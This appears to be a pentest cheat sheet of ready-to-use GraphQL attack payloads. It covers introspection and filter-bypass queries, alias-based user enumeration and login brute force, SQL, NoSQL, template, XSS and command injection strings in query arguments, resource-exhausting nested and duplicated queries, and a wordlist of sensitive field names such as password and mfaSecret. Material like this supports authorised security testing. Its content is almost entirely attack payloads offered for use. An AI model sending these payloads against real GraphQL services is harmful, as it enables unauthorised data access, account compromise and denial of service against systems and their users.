---
title: "GraphQL Security Cheat Sheet: Introspection and Query Attacks"
description: >-
  GraphQL testing queries for schema discovery, introspection restrictions, batch and alias attacks, argument injection and sensitive field exposure.
icon: diagram-project
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# GraphQL Injection

## GraphQL Injection — Cheat Sheet

{% hint style="info" %}
**What is GraphQL Injection?**

GraphQL exposes a typed query language that resolves fields through application code. Security flaws often lie in resolver authorization, downstream query construction, or resource limits; GraphQL syntax itself does not turn every supplied string into executable database syntax.
{% endhint %}

<details open>

<summary>Introspection Queries</summary>

{% code title="Full schema introspection — list all types and fields" overflow="wrap" %}
```json
{"query":"{__schema{types{name fields{name type{name kind ofType{name kind}}}}}}"}
```
{% endcode %}

{% code title="List root operation types" overflow="wrap" %}
```json
{"query":"{__schema{queryType{name} mutationType{name} subscriptionType{name}}}"}
```
{% endcode %}

{% code title="List all types with descriptions" overflow="wrap" %}
```json
{"query":"{__schema{types{name kind description}}}"}
```
{% endcode %}

{% code title="Enumerate fields and arguments for a specific type" overflow="wrap" %}
```json
{"query":"{__type(name:\"User\"){fields{name type{name} args{name type{name}}}}}"}
```
{% endcode %}

{% code title="List all directives" overflow="wrap" %}
```json
{"query":"{__schema{directives{name description locations args{name}}}}"}
```
{% endcode %}

</details>

<details open>

<summary>Introspection Bypass</summary>

{% code title="Unicode escape bypass for __schema" overflow="wrap" %}
```json
{"query":"{__sch\\u0065ma{types{name}}}"}
```
{% endcode %}

{% code title="GET method bypass — some WAFs only filter POST" overflow="wrap" %}
```text
GET /graphql?query={__schema{types{name}}}
```
{% endcode %}

{% code title="Named operation — may bypass operation name filters" overflow="wrap" %}
```json
{"query":"query IntrospectionQuery{__schema{types{name}}}","operationName":"IntrospectionQuery"}
```
{% endcode %}

{% code title="Common GraphQL endpoint paths" overflow="wrap" %}
```text
# Try alternative endpoints:
/graphql
/graphiql
/v1/graphql
/api/graphql
/query
/gql
```
{% endcode %}

</details>

<details open>

<summary>Batch &amp; Alias Attacks</summary>

{% code title="Array batching — bypass rate limiting by sending multiple queries in one request" overflow="wrap" %}
```json
[{"query":"{ me { id } }"},{"query":"{ me { email } }"},{"query":"{ me { role } }"}]
```
{% endcode %}

{% code title="Alias-based IDOR — enumerate users in a single query" overflow="wrap" %}
```json
{"query":"{ a:user(id:1){email} b:user(id:2){email} c:user(id:3){email} d:user(id:4){email} }"}
```
{% endcode %}

{% code title="Alias-based brute force — multiple login attempts in one request" overflow="wrap" %}
```json
{"query":"{ a:login(u:\"admin\",p:\"pass1\"){token} b:login(u:\"admin\",p:\"pass2\"){token} c:login(u:\"admin\",p:\"pass3\"){token} }"}
```
{% endcode %}

</details>

<details open>

<summary>Injection in Arguments</summary>

{% code title="SQL injection via GraphQL argument" overflow="wrap" %}
```json
{"query":"{ user(id: \"1 OR 1=1--\") { id name email } }"}
```
{% endcode %}

{% code title="SSTI via GraphQL argument" overflow="wrap" %}
```json
{"query":"{ search(query: \"{{7*7}}\") { results } }"}
```
{% endcode %}

{% code title="NoSQL injection via string argument" overflow="wrap" %}
```json
{"query":"{ user(name: \"admin' OR ''='\") { id } }"}
```
{% endcode %}

{% code title="Stored XSS via mutation input" overflow="wrap" %}
```json
{"query":"mutation { updateProfile(bio: \"<script>alert(1)</script>\") { id } }"}
```
{% endcode %}

{% code title="Command injection via mutation argument" overflow="wrap" %}
```json
{"query":"mutation { createPost(content: \"; ls -la\") { id } }"}
```
{% endcode %}

</details>

<details open>

<summary>Denial of Service</summary>

{% code title="Deeply nested query — exhaust server resources" overflow="wrap" %}
```json
{"query":"{ a { a { a { a { a { a { a { a { a { a { id } } } } } } } } } } }"}
```
{% endcode %}

{% code title="Field duplication — 500 repeated fields in one query" overflow="wrap" %}
```json
{"query":"{ user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } user { id } }"}
```
{% endcode %}

{% code title="Pagination abuse — request maximum records at every level" overflow="wrap" %}
```json
{"query":"{ users(first: 999999) { edges { node { posts(first: 999999) { edges { node { comments(first: 999999) { id } } } } } } } }"}
```
{% endcode %}

</details>

<details open>

<summary>Sensitive Field Discovery</summary>

{% code title="Wordlist for sensitive field enumeration after introspection" overflow="wrap" %}
```text
# Common sensitive fields to query:
password, passwordHash, secret, token, apiKey,
ssn, creditCard, dob, internalNote, adminFlag,
role, permissions, isAdmin, isSuperuser, mfaSecret,
resetToken, verificationCode, privateKey
```
{% endcode %}

{% code title="Check for deprecated fields — often contain legacy sensitive data" overflow="wrap" %}
```json
{"query":"{ __type(name: \"User\") { fields { name isDeprecated deprecationReason } } }"}
```
{% endcode %}

{% code title="Field suggestion abuse — typo triggers auto-suggest of valid fields" overflow="wrap" %}
```text
# Use field suggestion errors:
# Query a non-existent field → error message may suggest valid field names
{"query":"{ user { passwor } }"}
```
{% endcode %}

</details>
